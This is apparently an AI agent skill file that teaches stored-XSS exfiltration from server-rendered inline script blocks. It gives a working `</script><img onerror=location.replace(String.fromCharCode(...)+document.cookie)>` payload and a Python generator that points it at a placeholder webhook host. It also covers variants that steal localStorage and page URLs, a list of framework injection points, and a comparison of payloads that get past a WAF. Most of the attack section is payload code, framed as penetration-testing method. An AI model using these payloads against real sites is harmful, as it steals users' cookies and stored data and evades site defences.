---
name: inline-script-breakout-exfil
description: "Exfiltrate data from stored XSS inside inline script blocks when constrained by unquoted HTML attribute context, WAF, and CSP. Use when XSS payload lands inside server-rendered inline script and standard exfil (fetch, eval, atob) is blocked."
---

# Inline Script Breakout Exfiltration

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

## The Constraint Problem

After `</script>` closes an inline script tag, the browser's HTML parser takes over. If the payload lands in a JSON string value:

```html
<script>window.config = {"user":{"name":"</script><img src=x onerror=HANDLER>","role":"admin"}};</script>
```

The `onerror=HANDLER` is an **unquoted HTML attribute**. ASCII whitespace and `>` end the value. Quotes, `=`, `<`, and backticks are invalid in this syntax, but HTML error recovery may retain them rather than terminate it. The restricted alphabet below avoids relying on that recovery.

### Restricted-alphabet candidates

`eval('code')`, `atob("base64")`, `fetch('/path')`, `new XMLHttpRequest()`, `var x = 1`, `x = document.cookie` -- these contain characters outside the conservative alphabet used here; that alone does not prove browsers reject them.

### What still works

`alert(document.domain)`, `location.replace(URL)`, `String.fromCharCode(N,N,N)`, nested calls like `X(Y(Z))`, concatenation with `+`.

## The Exfiltration Technique

### Pattern: `location.replace(String.fromCharCode(...)+document.cookie)`

```
</script><img src=x onerror=location.replace(String.fromCharCode(CHARCODE_URL)+document.cookie)>
```

**Why this works:**
1. `location.replace()` -- navigates the page (method call, no `=`)
2. `String.fromCharCode(104,116,116,112,...)` -- builds URL without quotes
3. `+document.cookie` -- concatenates readable cookies
4. Navigation is NOT governed by CSP `connect-src`
5. Filtering is deployment-specific; this representation may still be detected or blocked

### Building the payload

```python
callback = "https://YOUR-WEBHOOK.example.com/callback?c="
char_codes = ",".join(str(ord(c)) for c in callback)

payload = f"</script><img src=x onerror=location.replace(String.fromCharCode({char_codes})+document.cookie)>"

# Verify no forbidden chars in onerror value
onerror = payload.split("onerror=")[1].rstrip(">")
forbidden = [c for c in onerror if c in ' "\'=<>`']
assert not forbidden, f"Forbidden chars: {forbidden}"
```

### Payload variants

**Exfil URL/path:** `onerror=location.replace(String.fromCharCode(...)+location.href)`

**Exfil localStorage:** `onerror=location.replace(String.fromCharCode(...)+localStorage.getItem(String.fromCharCode(107,101,121)))`

## Identifying Injection Targets

Server-rendered HTML containing user-controlled data inside `<script>` blocks:

| SDK/Pattern | Injection field |
|-------------|-----------------|
| LaunchDarkly | `user.name`, `user.email` in context |
| Segment/Analytics | User traits in `analytics.identify()` |
| Next.js SSR | Page props in `__NEXT_DATA__` |
| Nuxt.js SSR | State in `window.__NUXT__` |
| Django templates | `{{ variable\|safe }}` |
| Statsig/PostHog | User attributes in init |

### Verification steps

1. Set canary value in suspected field (e.g., `XSSCANARY123`)
2. Fetch page and search for canary in inline scripts
3. Check if `</script>` is escaped (`\u003c/script>` or `&lt;/script&gt;`)
4. If NOT escaped, inject `</script><img src=x onerror=alert(document.domain)>`
5. If alert fires, use `String.fromCharCode` exfil technique

## Example WAF Comparisons

The verdicts below describe a possible filter configuration, not universal behavior. Reproduce the controls on the actual target.

| Payload pattern | Verdict | Why |
|-----------------|---------|-----|
| `<script>fetch(...)</script>` | BLOCKED | `<script>` tag |
| `<img onerror=eval(atob("..."))>` | BLOCKED | `eval(atob(` |
| `<img onerror=location.replace(String.fromCharCode(...)+document.cookie)>` | PASSED | No trigger patterns |

## Limitations

- Inline-event CSP restrictions must permit the handler; navigation behavior does not bypass that requirement.
- Use synthetic values and an existing controlled receiver to validate transmission.
- `HttpOnly` cookies are NOT in `document.cookie` -- but same-origin fetch sends them automatically
- The redirect is visible to the victim (not stealthy)
- Very long URLs may be truncated by the browser

## Related Skills

- **self-xss-escalation** -- When XSS only fires in your own session
- **csp-bypass** -- When CSP blocks inline scripts entirely
- **dom-vulnerability-detection** -- Finding client-side sinks
